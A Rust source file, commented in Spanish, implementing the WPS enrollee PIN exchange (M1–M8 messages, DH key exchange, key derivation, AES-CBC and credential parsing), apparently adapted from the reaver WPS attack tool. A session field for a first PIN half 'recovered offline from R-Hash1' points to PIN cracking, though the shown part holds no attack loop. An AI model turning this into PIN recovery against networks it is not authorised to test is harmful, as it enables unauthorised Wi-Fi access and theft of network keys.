// WPS enrollee PIN (Simple Configuration) — protocolo puro, sin transporte.
//
// Extraído del prototipo AIC (cont.98/E0-44) y completado a M1–M8 siguiendo
// hostap `wps_enrollee.c`/`wps_registrar.c`/`wps_attr_build.c` del fork
// t6x/reaver-wps-fork-t6x (E0-46 F1). Compartido por el worker AIC y el
// futuro transporte RT3070 (F2). Sin red, sin USB: solo bytes.
//
// Correcciones frente al prototipo original (nunca verificado contra un
// registrador real porque la asociación AIC no completaba):
// - Message Type on-wire es 0x04..0x0c (M1..M8), no 1..4.
// - Version es 1 byte (0x10), no u16.
// - AssocState en M1 es u16 (hostap: NOT_ASSOC).
// - Encrypted Settings = AES-128-CBC (KEK) con IV prefijado y padding
//   PKCS#7, no AES Key Wrap.

use num_bigint::BigUint;
use num_bigint::ToBigUint;

// ── Tipos de mensaje on-wire (atributo 0x1022) ──────────────────────────────
pub const MSG_M1: u8 = 0x04;
pub const MSG_M2: u8 = 0x05;
pub const MSG_M2D: u8 = 0x06;
pub const MSG_M3: u8 = 0x07;
pub const MSG_M4: u8 = 0x08;
pub const MSG_M5: u8 = 0x09;
pub const MSG_M6: u8 = 0x0a;
pub const MSG_M7: u8 = 0x0b;
pub const MSG_M8: u8 = 0x0c;
pub const MSG_WSC_ACK: u8 = 0x0d;
pub const MSG_WSC_NACK: u8 = 0x0e;
pub const MSG_WSC_DONE: u8 = 0x0f;

// ── Config Error (atributo 0x1009) ──────────────────────────────────────────
pub const CFG_NO_ERROR: u16 = 0;
pub const CFG_SETUP_LOCKED: u16 = 15;
pub const CFG_DEV_PWD_AUTH_FAILURE: u16 = 18;

// ── Etiquetas de atributo usadas aquí ───────────────────────────────────────
const TAG_VERSION: u16 = 0x104A;
const TAG_MSG_TYPE: u16 = 0x1022;
const TAG_CONFIG_ERROR: u16 = 0x1009;
const TAG_AUTHENTICATOR: u16 = 0x1005;
const TAG_KEY_WRAP_AUTH: u16 = 0x101E;
const TAG_ENCR_SETTINGS: u16 = 0x1018;
const TAG_REGISTRAR_NONCE: u16 = 0x1039;
const TAG_ENROLLEE_NONCE: u16 = 0x101A;
const TAG_PUBLIC_KEY: u16 = 0x1032;
const TAG_MAC_ADDR: u16 = 0x1020;
const TAG_E_HASH1: u16 = 0x1014;
const TAG_E_HASH2: u16 = 0x1015;
const TAG_E_SNONCE1: u16 = 0x1016;
const TAG_E_SNONCE2: u16 = 0x1017;
const TAG_R_HASH1: u16 = 0x103D;
const TAG_R_HASH2: u16 = 0x103E;
const TAG_R_SNONCE1: u16 = 0x103F;
const TAG_R_SNONCE2: u16 = 0x1040;
const TAG_CRED: u16 = 0x100E;
const TAG_NETWORK_INDEX: u16 = 0x1026;
const TAG_NETWORK_KEY: u16 = 0x1027;
const TAG_NETWORK_KEY_INDEX: u16 = 0x1028;
const TAG_SSID: u16 = 0x1045;
const TAG_AUTH_TYPE: u16 = 0x1003;
const TAG_ENCR_TYPE: u16 = 0x100F;

// ── DH 1536 (RFC 3526 grupo 5, primo de hostap dh5) ─────────────────────────
const DH_PRIME_1536: [u8; 192] = [
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0xC9,0x0F,0xDA,0xA2,0x21,0x68,0xC2,0x34,
    0xC4,0xC6,0x62,0x8B,0x80,0xDC,0x1C,0xD1,
    0x29,0x02,0x4E,0x08,0x8A,0x67,0xCC,0x74,
    0x02,0x0B,0xBE,0xA6,0x3B,0x13,0x9B,0x22,
    0x51,0x4A,0x08,0x79,0x8E,0x34,0x04,0xDD,
    0xEF,0x95,0x19,0xB3,0xCD,0x3A,0x43,0x1B,
    0x30,0x2B,0x0A,0x6D,0xF2,0x5F,0x14,0x37,
    0x4F,0xE1,0x35,0x6D,0x6D,0x51,0xC2,0x45,
    0xE4,0x85,0xB5,0x76,0x62,0x5E,0x7E,0xC6,
    0xF4,0x4C,0x42,0xE9,0xA6,0x37,0xED,0x6B,
    0x0B,0xFF,0x5C,0xB6,0xF4,0x06,0xB7,0xED,
    0xEE,0x38,0x6B,0xFB,0x5A,0x89,0x9F,0xA5,
    0xAE,0x9F,0x24,0x11,0x7C,0x4B,0x1F,0xE6,
    0x49,0x28,0x66,0x51,0xEC,0xE4,0x5B,0x3D,
    0xC2,0x00,0x7C,0xB8,0xA1,0x63,0xBF,0x05,
    0x98,0xDA,0x48,0x36,0x1C,0x55,0xD3,0x9A,
    0x69,0x16,0x3F,0xA8,0xFD,0x24,0xCF,0x5F,
    0x83,0x65,0x5D,0x23,0xDC,0xA3,0xAD,0x96,
    0x1C,0x62,0xF3,0x56,0x20,0x85,0x52,0xBB,
    0x9E,0xD5,0x29,0x07,0x70,0x96,0x96,0x6D,
    0x67,0x0C,0x35,0x4E,0x4A,0xBC,0x98,0x04,
    0xF1,0x74,0x6C,0x08,0xCA,0x23,0x73,0x27,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
];

pub fn dh_prime() -> BigUint {
    BigUint::from_bytes_be(&DH_PRIME_1536)
}

pub fn dh_pubkey(privk: &BigUint) -> [u8; 192] {
    let pubk = 2u32.to_biguint().unwrap().modpow(privk, &dh_prime());
    let bytes = pubk.to_bytes_be();
    let mut out = [0u8; 192];
    out[192 - bytes.len()..].copy_from_slice(&bytes);
    out
}

/// Secreto compartido DH a 192 B big-endian con cero a la izquierda
/// (hostap: `wpabuf_zeropad(shared, 192)`).
pub fn dh_shared(peer_pub: &[u8], privk: &BigUint) -> [u8; 192] {
    let peer = BigUint::from_bytes_be(peer_pub);
    let shared = peer.modpow(privk, &dh_prime());
    let bytes = shared.to_bytes_be();
    let mut out = [0u8; 192];
    if bytes.len() <= 192 {
        out[192 - bytes.len()..].copy_from_slice(&bytes);
    } else {
        out.copy_from_slice(&bytes[bytes.len() - 192..]);
    }
    out
}

pub fn hmac_sha256(key: &[u8], parts: &[&[u8]]) -> [u8; 32] {
    use hmac::{Hmac, Mac};
    use sha2::Sha256;
    let mut mac = <Hmac<Sha256> as Mac>::new_from_slice(key).expect("hmac key");
    for p in parts {
        mac.update(p);
    }
    let out = mac.finalize().into_bytes();
    let mut r = [0u8; 32];
    r.copy_from_slice(&out);
    r
}

/// KDF de hostap sin prefijo de contexto: `HMAC(key, BE32(i) || label || BE32(bits))`.
pub fn wps_kdf(key: &[u8], label: &[u8], out_len: usize) -> Vec<u8> {
    let mut out = Vec::with_capacity(out_len);
    let mut i: u32 = 1;
    while out.len() < out_len {
        let mut block = Vec::with_capacity(4 + label.len() + 4);
        block.extend_from_slice(&i.to_be_bytes());
        block.extend_from_slice(label);
        block.extend_from_slice(&((out_len * 8) as u32).to_be_bytes());
        out.extend_from_slice(&hmac_sha256(key, &[&block]));
        i += 1;
    }
    out.truncate(out_len);
    out
}

pub fn wps_pin_checksum(mut pin: u32) -> u32 {
    let mut accum: u32 = 0;
    while pin > 0 {
        accum += 3 * (pin % 10);
        pin /= 10;
        accum += pin % 10;
        pin /= 10;
    }
    (10 - (accum % 10)) % 10
}

pub fn wps_attr(tag: u16, val: &[u8]) -> Vec<u8> {
    let mut v = Vec::with_capacity(4 + val.len());
    v.extend_from_slice(&tag.to_be_bytes());
    v.extend_from_slice(&(val.len() as u16).to_be_bytes());
    v.extend_from_slice(val);
    v
}

pub fn wps_parse_tlvs(payload: &[u8]) -> Vec<(u16, Vec<u8>)> {
    let mut out = Vec::new();
    let mut i = 0usize;
    while i + 4 <= payload.len() {
        let tag = u16::from_be_bytes([payload[i], payload[i + 1]]);
        let len = u16::from_be_bytes([payload[i + 2], payload[i + 3]]) as usize;
        if i + 4 + len > payload.len() {
            break;
        }
        out.push((tag, payload[i + 4..i + 4 + len].to_vec()));
        i += 4 + len;
    }
    out
}

pub fn wps_attr_get<'a>(tlvs: &'a [(u16, Vec<u8>)], tag: u16) -> Option<&'a [u8]> {
    tlvs.iter().find(|(t, _)| *t == tag).map(|(_, v)| v.as_slice())
}

/// M1 del enrollee según hostap `wps_build_m1` (atributos esenciales).
/// M1 del enrollee segun hostap `wps_build_m1` (atributos esenciales).
pub fn wps_build_m1_bytes(sta: &[u8; 6], uuid_e: &[u8; 16], nonce_e: &[u8; 16], pub_e: &[u8; 192]) -> Vec<u8> {
    wps_build_m1_bytes_with(sta, uuid_e, nonce_e, pub_e, 0x0000, 0x0104)
}

/// M1 para PBC (Push Button): DevicePasswordID=0x0004, ConfigMethods incluye PushButton.
pub fn wps_build_m1_bytes_pbc(sta: &[u8; 6], uuid_e: &[u8; 16], nonce_e: &[u8; 16], pub_e: &[u8; 192]) -> Vec<u8> {
    wps_build_m1_bytes_with(sta, uuid_e, nonce_e, pub_e, 0x0004, 0x0280)
}

fn wps_build_m1_bytes_with(
    sta: &[u8; 6],
    uuid_e: &[u8; 16],
    nonce_e: &[u8; 16],
    pub_e: &[u8; 192],
    dev_password_id: u16,
    config_methods: u16,
) -> Vec<u8> {
    let mut m = Vec::with_capacity(512);
    let mut put = |tag: u16, val: &[u8]| m.extend_from_slice(&wps_attr(tag, val));
    put(TAG_VERSION, &[0x10]); // Version 1.0 (1 byte, hostap)
    put(TAG_MSG_TYPE, &[MSG_M1]);
    put(0x1047, uuid_e); // UUID-E
    put(TAG_MAC_ADDR, sta);
    put(TAG_ENROLLEE_NONCE, nonce_e);
    put(TAG_PUBLIC_KEY, pub_e);
    put(0x1004, &0x0022u16.to_be_bytes()); // AuthTypeFlags WPA-PSK|WPA2-PSK
    put(0x1010, &0x000Cu16.to_be_bytes()); // EncrTypeFlags TKIP|AES
    put(0x100D, &[0x01]); // ConnTypeFlags ESS
    put(0x1008, &config_methods.to_be_bytes()); // ConfigMethods
    put(0x1044, &[1]); // WPSState not configured
    put(0x1021, b"UIFIPILL"); // Manufacturer (hostap exige en M1)
    put(0x1023, b"UIFIPILL"); // Model Name
    put(0x1024, b"1.0"); // Model Number
    put(0x1042, b"UIFIPILL-0000"); // Serial Number
    put(0x1054, &[0x00, 0x01, 0x00, 0x50, 0xF2, 0x04, 0x00, 0x01]); // PrimaryDevType Computer/PC (OUI 00:50:F2:04, subcat 0x0001)
    put(0x1011, b"UIFIPILL"); // DeviceName
    put(0x103C, &[0x03]); // RFBands 2.4+5
    put(0x1002, &0u16.to_be_bytes()); // AssocState NOT_ASSOC (hostap)
    put(0x1012, &dev_password_id.to_be_bytes()); // DevPasswordID (0=PIN, 4=PBC)
    put(TAG_CONFIG_ERROR, &0u16.to_be_bytes());
    put(0x102D, &0x80060001u32.to_be_bytes()); // OSVersion (bit 0x80000000 como hostap/reaver)
    put(0x1049, &[0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]); // WFA VendorExt Version2=2.0
    m
}

/// Identidad EAP-WSC de un enrollee (hostap WSC_ID_ENROLLEE).
pub const WSC_ID_ENROLLEE: &[u8] = b"WFA-SimpleConfig-Enrollee-1-0";

/// EAP-Response/Identity con la identidad WSC de enrollee (code 2, type 1).
pub fn build_eap_identity_response(id: u8, identity: &[u8]) -> Vec<u8> {
    let mut e = Vec::with_capacity(5 + identity.len());
    e.push(2);
    e.push(id);
    e.extend_from_slice(&((5 + identity.len()) as u16).to_be_bytes());
    e.push(1);
    e.extend_from_slice(identity);
    e
}

/// EAP Expanded WFA-SimpleConfig (code, id, len, type FE, OUI, vtype, opcode,
/// flags, payload). hostap `eap_msg_alloc(EAP_VENDOR_WFA, WSC, 2+len)`: el
/// largo EAP incluye cabecera (4) + tipo (1) + vendor-id (3) + vendor-type (4)
/// + op-code (1) + flags (1) + payload = 14 + payload.
pub fn build_eap_wfa(code: u8, id: u8, opcode: u8, payload: &[u8]) -> Vec<u8> {
    let mut e = Vec::with_capacity(14 + payload.len());
    e.push(code);
    e.push(id);
    e.extend_from_slice(&((14 + payload.len()) as u16).to_be_bytes());
    e.push(0xFE);
    e.extend_from_slice(&[0x00, 0x37, 0x2A]);
    e.extend_from_slice(&1u32.to_be_bytes());
    e.push(opcode);
    e.push(0); // Flags (sin fragmentacion)
    e.extend_from_slice(payload);
    e
}

// ── Control WSC (WSC_ACK / WSC_Done) y M2D ──────────────────────────────────

/// Mensaje de control WSC (hostap `wps_build_wsc_ack`/`wps_build_wsc_done`):
/// Version, Message Type (0x0d ACK / 0x0f Done), Enrollee Nonce, Registrar
/// Nonce y WFA VendorExt Version2=2.0.
fn wps_build_control(msg_type: u8, enrollee_nonce: &[u8; 16], registrar_nonce: &[u8; 16]) -> Vec<u8> {
    let mut m = Vec::with_capacity(64);
    m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
    m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[msg_type]));
    m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, enrollee_nonce));
    m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, registrar_nonce));
    m.extend_from_slice(&wps_attr(0x1049, &[0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]));
    m
}

/// WSC_ACK del enrollee como respuesta a M2D. Devuelve los nonces que trajo
/// M2D (enrollee propio + registrar del AP).
pub fn wps_build_wsc_ack(enrollee_nonce: &[u8; 16], registrar_nonce: &[u8; 16]) -> Vec<u8> {
    wps_build_control(MSG_WSC_ACK, enrollee_nonce, registrar_nonce)
}

/// WSC_Done del enrollee tras procesar M8 (hostap `wps_build_wsc_done`).
pub fn wps_build_wsc_done(enrollee_nonce: &[u8; 16], registrar_nonce: &[u8; 16]) -> Vec<u8> {
    wps_build_control(MSG_WSC_DONE, enrollee_nonce, registrar_nonce)
}

/// M2D recibido del AP: nonces para responder WSC_ACK y ConfigError.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct M2dInfo {
    pub enrollee_nonce: [u8; 16],
    pub registrar_nonce: [u8; 16],
    pub config_error: u16,
}

/// Parsea un M2D (payload de EAP-Expanded WSC_MSG). Valida Message Type=M2D
/// y extrae Enrollee Nonce, Registrar Nonce (16 B) y ConfigError. M2D no es
/// un rechazo del PIN: indica que el registrador no tiene device password
/// disponible para este enrollee; el enrollee responde WSC_ACK y sigue a la
/// espera de M2 (hostap `wps_enrollee_get_msg` case RECEIVED_M2D).
pub fn parse_m2d(payload: &[u8]) -> Result<M2dInfo, WpsError> {
    let tlvs = wps_parse_tlvs(payload);
    let mt = wps_attr_get(&tlvs, TAG_MSG_TYPE).and_then(|v| v.first().copied()).unwrap_or(0);
    if mt != MSG_M2D {
        return Err(WpsError::BadMsgType(mt));
    }
    let en = wps_attr_get(&tlvs, TAG_ENROLLEE_NONCE).ok_or(WpsError::MissingAttr(TAG_ENROLLEE_NONCE))?;
    if en.len() != 16 {
        return Err(WpsError::BadAttrLen(TAG_ENROLLEE_NONCE));
    }
    let rn = wps_attr_get(&tlvs, TAG_REGISTRAR_NONCE).ok_or(WpsError::MissingAttr(TAG_REGISTRAR_NONCE))?;
    if rn.len() != 16 {
        return Err(WpsError::BadAttrLen(TAG_REGISTRAR_NONCE));
    }
    let config_error = match wps_attr_get(&tlvs, TAG_CONFIG_ERROR) {
        Some(c) if c.len() >= 2 => u16::from_be_bytes([c[0], c[1]]),
        Some(_) => return Err(WpsError::BadAttrLen(TAG_CONFIG_ERROR)),
        None => 0,
    };
    let mut enrollee_nonce = [0u8; 16];
    enrollee_nonce.copy_from_slice(en);
    let mut registrar_nonce = [0u8; 16];
    registrar_nonce.copy_from_slice(rn);
    Ok(M2dInfo { enrollee_nonce, registrar_nonce, config_error })
}

// ── Derivación de claves (hostap wps_derive_keys / wps_derive_psk) ──────────

pub struct DerivedKeys {
    pub authkey: [u8; 32],
    pub kek: [u8; 16],
    pub emsk: [u8; 32],
}

/// DHKey = SHA256(shared192); KDK = HMAC(DHKey, nonce_e || mac_e || nonce_r);
/// keys = KDF(KDK, "Wi-Fi Easy and Secure Key Derivation", 80).
pub fn derive_keys_from_shared(
    shared192: &[u8; 192],
    nonce_e: &[u8; 16],
    mac_e: &[u8; 6],
    nonce_r: &[u8; 16],
) -> DerivedKeys {
    use sha2::{Digest, Sha256};
    let mut hasher = Sha256::new();
    hasher.update(shared192);
    let dhkey = hasher.finalize();
    let kdk = hmac_sha256(&dhkey, &[nonce_e, mac_e, nonce_r]);
    let keys = wps_kdf(&kdk, b"Wi-Fi Easy and Secure Key Derivation", 80);
    DerivedKeys {
        authkey: keys[0..32].try_into().unwrap(),
        kek: keys[32..48].try_into().unwrap(),
        emsk: keys[48..80].try_into().unwrap(),
    }
}

/// PSK1 = HMAC(AuthKey, pin[..ceil(len/2)])[..16];
/// PSK2 = HMAC(AuthKey, pin[ceil(len/2)..])[..16].
pub fn derive_psk_halves(authkey: &[u8; 32], pin: &[u8]) -> ([u8; 16], [u8; 16]) {
    let half = (pin.len() + 1) / 2;
    let h1 = hmac_sha256(authkey, &[&pin[..half]]);
    let h2 = hmac_sha256(authkey, &[&pin[half..]]);
    let mut p1 = [0u8; 16];
    let mut p2 = [0u8; 16];
    p1.copy_from_slice(&h1[..16]);
    p2.copy_from_slice(&h2[..16]);
    (p1, p2)
}

/// Localiza un TLV y lo retira del buffer (para Authenticator/KeyWrapAuth,
/// que se calculan/validan sobre el mensaje sin ese atributo).
fn strip_tlv(payload: &[u8], tag: u16) -> (Vec<u8>, Option<Vec<u8>>) {
    let mut i = 0usize;
    while i + 4 <= payload.len() {
        let t = u16::from_be_bytes([payload[i], payload[i + 1]]);
        let len = u16::from_be_bytes([payload[i + 2], payload[i + 3]]) as usize;
        if i + 4 + len > payload.len() {
            break;
        }
        if t == tag {
            let mut out = Vec::with_capacity(payload.len() - 4 - len);
            out.extend_from_slice(&payload[..i]);
            out.extend_from_slice(&payload[i + 4 + len..]);
            return (out, Some(payload[i + 4..i + 4 + len].to_vec()));
        }
        i += 4 + len;
    }
    (payload.to_vec(), None)
}

pub fn authenticator_for(authkey: &[u8; 32], prev_msg: &[u8], curr_without_auth: &[u8]) -> [u8; 8] {
    let mac = hmac_sha256(authkey, &[prev_msg, curr_without_auth]);
    let mut out = [0u8; 8];
    out.copy_from_slice(&mac[..8]);
    out
}

pub fn verify_authenticator(authkey: &[u8; 32], prev_msg: &[u8], curr_full: &[u8]) -> bool {
    let (stripped, auth) = strip_tlv(curr_full, TAG_AUTHENTICATOR);
    match auth {
        Some(a) if a.len() == 8 => authenticator_for(authkey, prev_msg, &stripped).as_slice() == a.as_slice(),
        _ => false,
    }
}

fn append_authenticator(authkey: &[u8; 32], prev_msg: &[u8], msg: &mut Vec<u8>) {
    let mac = authenticator_for(authkey, prev_msg, msg);
    msg.extend_from_slice(&wps_attr(TAG_AUTHENTICATOR, &mac));
}

// ── AES-128 (sin dependencias externas; verificado con FIPS-197) ────────────

fn gf_mul(mut a: u8, mut b: u8) -> u8 {
    let mut r: u8 = 0;
    while b != 0 {
        if b & 1 != 0 {
            r ^= a;
        }
        let hi = a & 0x80;
        a <<= 1;
        if hi != 0 {
            a ^= 0x1b;
        }
        b >>= 1;
    }
    r
}

fn gf_inv(a: u8) -> u8 {
    if a == 0 {
        return 0;
    }
    // a^254 en GF(2^8)
    let mut r: u8 = 1;
    let mut base = a;
    let mut exp = 254u16;
    while exp > 0 {
        if exp & 1 != 0 {
            r = gf_mul(r, base);
        }
        base = gf_mul(base, base);
        exp >>= 1;
    }
    r
}

struct Aes128 {
    round_keys: [[u8; 16]; 11],
    sbox: [u8; 256],
    inv_sbox: [u8; 256],
}

impl Aes128 {
    fn new(key: &[u8; 16]) -> Aes128 {
        let mut sbox = [0u8; 256];
        let mut inv_sbox = [0u8; 256];
        for i in 0..256 {
            let inv = gf_inv(i as u8);
            let s = inv ^ inv.rotate_left(1) ^ inv.rotate_left(2) ^ inv.rotate_left(3) ^ inv.rotate_left(4) ^ 0x63;
            sbox[i] = s;
            inv_sbox[s as usize] = i as u8;
        }
        // Expansión de clave (Nk=4, Nr=10)
        let mut w = [[0u8; 4]; 44];
        for i in 0..4 {
            w[i] = [key[4 * i], key[4 * i + 1], key[4 * i + 2], key[4 * i + 3]];
        }
        let rcon = [0x01u8, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36];
        for i in 4..44 {
            let mut t = w[i - 1];
            if i % 4 == 0 {
                t = [
                    sbox[t[1] as usize] ^ rcon[i / 4 - 1],
                    sbox[t[2] as usize],
                    sbox[t[3] as usize],
                    sbox[t[0] as usize],
                ];
            }
            for j in 0..4 {
                w[i][j] = w[i - 4][j] ^ t[j];
            }
        }
        let mut round_keys = [[0u8; 16]; 11];
        for r in 0..11 {
            for c in 0..4 {
                for j in 0..4 {
                    round_keys[r][4 * c + j] = w[4 * r + c][j];
                }
            }
        }
        Aes128 { round_keys, sbox, inv_sbox }
    }

    fn add_round_key(state: &mut [u8; 16], rk: &[u8; 16]) {
        for i in 0..16 {
            state[i] ^= rk[i];
        }
    }

    fn encrypt_block(&self, input: &[u8; 16]) -> [u8; 16] {
        let mut s = *input;
        Self::add_round_key(&mut s, &self.round_keys[0]);
        for round in 1..10 {
            for b in s.iter_mut() {
                *b = self.sbox[*b as usize];
            }
            shift_rows(&mut s);
            mix_columns(&mut s);
            Self::add_round_key(&mut s, &self.round_keys[round]);
        }
        for b in s.iter_mut() {
            *b = self.sbox[*b as usize];
        }
        shift_rows(&mut s);
        Self::add_round_key(&mut s, &self.round_keys[10]);
        s
    }

    fn decrypt_block(&self, input: &[u8; 16]) -> [u8; 16] {
        let mut s = *input;
        Self::add_round_key(&mut s, &self.round_keys[10]);
        for round in (1..10).rev() {
            inv_shift_rows(&mut s);
            for b in s.iter_mut() {
                *b = self.inv_sbox[*b as usize];
            }
            Self::add_round_key(&mut s, &self.round_keys[round]);
            inv_mix_columns(&mut s);
        }
        inv_shift_rows(&mut s);
        for b in s.iter_mut() {
            *b = self.inv_sbox[*b as usize];
        }
        Self::add_round_key(&mut s, &self.round_keys[0]);
        s
    }
}

fn shift_rows(s: &mut [u8; 16]) {
    // Estado indexado [row + 4*col]; fila r rota a la izquierda r.
    let t = *s;
    for r in 0..4 {
        for c in 0..4 {
            s[r + 4 * c] = t[r + 4 * ((c + r) % 4)];
        }
    }
}

fn inv_shift_rows(s: &mut [u8; 16]) {
    let t = *s;
    for r in 0..4 {
        for c in 0..4 {
            s[r + 4 * c] = t[r + 4 * ((c + 4 - r) % 4)];
        }
    }
}

fn mix_columns(s: &mut [u8; 16]) {
    for c in 0..4 {
        let i = 4 * c;
        let (a0, a1, a2, a3) = (s[i], s[i + 1], s[i + 2], s[i + 3]);
        s[i] = gf_mul(a0, 2) ^ gf_mul(a1, 3) ^ a2 ^ a3;
        s[i + 1] = a0 ^ gf_mul(a1, 2) ^ gf_mul(a2, 3) ^ a3;
        s[i + 2] = a0 ^ a1 ^ gf_mul(a2, 2) ^ gf_mul(a3, 3);
        s[i + 3] = gf_mul(a0, 3) ^ a1 ^ a2 ^ gf_mul(a3, 2);
    }
}

fn inv_mix_columns(s: &mut [u8; 16]) {
    for c in 0..4 {
        let i = 4 * c;
        let (a0, a1, a2, a3) = (s[i], s[i + 1], s[i + 2], s[i + 3]);
        s[i] = gf_mul(a0, 14) ^ gf_mul(a1, 11) ^ gf_mul(a2, 13) ^ gf_mul(a3, 9);
        s[i + 1] = gf_mul(a0, 9) ^ gf_mul(a1, 14) ^ gf_mul(a2, 11) ^ gf_mul(a3, 13);
        s[i + 2] = gf_mul(a0, 13) ^ gf_mul(a1, 9) ^ gf_mul(a2, 14) ^ gf_mul(a3, 11);
        s[i + 3] = gf_mul(a0, 11) ^ gf_mul(a1, 13) ^ gf_mul(a2, 9) ^ gf_mul(a3, 14);
    }
}

pub fn aes128_cbc_encrypt(key: &[u8; 16], iv: &[u8; 16], data: &[u8]) -> Vec<u8> {
    debug_assert_eq!(data.len() % 16, 0);
    let aes = Aes128::new(key);
    let mut out = Vec::with_capacity(data.len());
    let mut prev = *iv;
    for chunk in data.chunks_exact(16) {
        let mut block = [0u8; 16];
        for i in 0..16 {
            block[i] = chunk[i] ^ prev[i];
        }
        let enc = aes.encrypt_block(&block);
        out.extend_from_slice(&enc);
        prev = enc;
    }
    out
}

pub fn aes128_cbc_decrypt(key: &[u8; 16], iv: &[u8; 16], data: &[u8]) -> Vec<u8> {
    debug_assert_eq!(data.len() % 16, 0);
    let aes = Aes128::new(key);
    let mut out = Vec::with_capacity(data.len());
    let mut prev = *iv;
    for chunk in data.chunks_exact(16) {
        let mut block = [0u8; 16];
        block.copy_from_slice(chunk);
        let dec = aes.decrypt_block(&block);
        for i in 0..16 {
            out.push(dec[i] ^ prev[i]);
        }
        prev = block;
    }
    out
}

/// Encrypted Settings (hostap): `IV(16) || AES-128-CBC(KEK, PKCS7(plain))`.
pub fn encrypt_settings(kek: &[u8; 16], iv: &[u8; 16], plain: &[u8]) -> Vec<u8> {
    let pad_len = 16 - (plain.len() % 16);
    let mut padded = plain.to_vec();
    padded.extend(std::iter::repeat(pad_len as u8).take(pad_len));
    let mut out = Vec::with_capacity(16 + padded.len());
    out.extend_from_slice(iv);
    out.extend_from_slice(&aes128_cbc_encrypt(kek, iv, &padded));
    out
}

pub fn decrypt_settings(kek: &[u8; 16], enc: &[u8]) -> Option<Vec<u8>> {
    if enc.len() < 32 || enc.len() % 16 != 0 {
        return None;
    }
    let mut iv = [0u8; 16];
    iv.copy_from_slice(&enc[..16]);
    let mut plain = aes128_cbc_decrypt(kek, &iv, &enc[16..]);
    let pad = *plain.last()? as usize;
    if pad == 0 || pad > plain.len() || pad > 16 {
        return None;
    }
    if plain[plain.len() - pad..].iter().any(|&b| b as usize != pad) {
        return None;
    }
    plain.truncate(plain.len() - pad);
    Some(plain)
}

// ── Errores y Credential ────────────────────────────────────────────────────

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WpsError {
    BadMsgType(u8),
    MissingAttr(u16),
    BadAttrLen(u16),
    Config(u16),
    FirstHalfRejected(u16),
    FirstHalfMismatch,
    SecondHalfMismatch,
    BadAuthenticator,
    BadKeyWrapAuth,
    DecryptFailed,
    NoKeys,
    BadCredential,
}

impl std::fmt::Display for WpsError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            WpsError::BadMsgType(t) => write!(f, "msg_type_incorrecto={t}"),
            WpsError::MissingAttr(t) => write!(f, "attr_ausente=0x{t:04x}"),
            WpsError::BadAttrLen(t) => write!(f, "attr_longitud_mala=0x{t:04x}"),
            WpsError::Config(c) => write!(f, "config_error={c}"),
            WpsError::FirstHalfRejected(c) => write!(f, "primera_mitad_rechazada cfg_error={c}"),
            WpsError::FirstHalfMismatch => write!(f, "r_hash1_no_coincide"),
            WpsError::SecondHalfMismatch => write!(f, "r_hash2_no_coincide"),
            WpsError::BadAuthenticator => write!(f, "authenticator_invalido"),
            WpsError::BadKeyWrapAuth => write!(f, "key_wrap_auth_invalido"),
            WpsError::DecryptFailed => write!(f, "descifrado_settings_fallido"),
            WpsError::NoKeys => write!(f, "claves_no_derivadas"),
            WpsError::BadCredential => write!(f, "credential_invalida"),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Credential {
    pub network_index: u8,
    pub ssid: String,
    pub auth_type: u16,
    pub encr_type: u16,
    pub key_index: u8,
    pub psk: Vec<u8>,
    pub mac_addr: Option<[u8; 6]>,
}

pub fn parse_credential(bytes: &[u8]) -> Option<Credential> {
    let tlvs = wps_parse_tlvs(bytes);
    let ssid = wps_attr_get(&tlvs, TAG_SSID)?;
    let key = wps_attr_get(&tlvs, TAG_NETWORK_KEY)?;
    let mut mac_addr = None;
    if let Some(m) = wps_attr_get(&tlvs, TAG_MAC_ADDR) {
        if m.len() == 6 {
            mac_addr = Some(m.try_into().ok()?);
        }
    }
    Some(Credential {
        network_index: wps_attr_get(&tlvs, TAG_NETWORK_INDEX).and_then(|v| v.first().copied()).unwrap_or(1),
        ssid: String::from_utf8_lossy(ssid).into_owned(),
        auth_type: wps_attr_get(&tlvs, TAG_AUTH_TYPE).and_then(|v| if v.len() >= 2 { Some(u16::from_be_bytes([v[0], v[1]])) } else { None }).unwrap_or(0),
        encr_type: wps_attr_get(&tlvs, TAG_ENCR_TYPE).and_then(|v| if v.len() >= 2 { Some(u16::from_be_bytes([v[0], v[1]])) } else { None }).unwrap_or(0),
        key_index: wps_attr_get(&tlvs, TAG_NETWORK_KEY_INDEX).and_then(|v| v.first().copied()).unwrap_or(1),
        psk: key.to_vec(),
        mac_addr,
    })
}

// ── Sesión enrollee ─────────────────────────────────────────────────────────

pub struct EnrolleeSession {
    pub mac_e: [u8; 6],
    pub uuid_e: [u8; 16],
    pub nonce_e: [u8; 16],
    pub pub_e: [u8; 192],
    privk: BigUint,
    keys: Option<DerivedKeys>,
    psk1: [u8; 16],
    psk2: [u8; 16],
    es1: [u8; 16],
    es2: [u8; 16],
    pub nonce_r: [u8; 16],
    pub pub_r: [u8; 192],
    r_hash2_saved: [u8; 32],
    /// Primera mitad recuperada offline de R-Hash1 (para el checksum de la 2ª).
    p1_found: Option<u16>,
}

impl EnrolleeSession {
    pub fn new(mac_e: [u8; 6], uuid_e: [u8; 16], nonce_e: [u8; 16], privk: BigUint) -> EnrolleeSession {
        let pub_e = dh_pubkey(&privk);
        EnrolleeSession {
            mac_e,
            uuid_e,
            nonce_e,
            pub_e,
            privk,
            keys: None,
            psk1: [0; 16],
            psk2: [0; 16],
            es1: [0; 16],
            es2: [0; 16],
            nonce_r: [0; 16],
            pub_r: [0; 192],
            r_hash2_saved: [0; 32],
            p1_found: None,
        }
    }

    pub fn build_m1(&self) -> Vec<u8> {
        wps_build_m1_bytes(&self.mac_e, &self.uuid_e, &self.nonce_e, &self.pub_e)
    }

    pub fn build_m1_pbc(&self) -> Vec<u8> {
        wps_build_m1_bytes_pbc(&self.mac_e, &self.uuid_e, &self.nonce_e, &self.pub_e)
    }

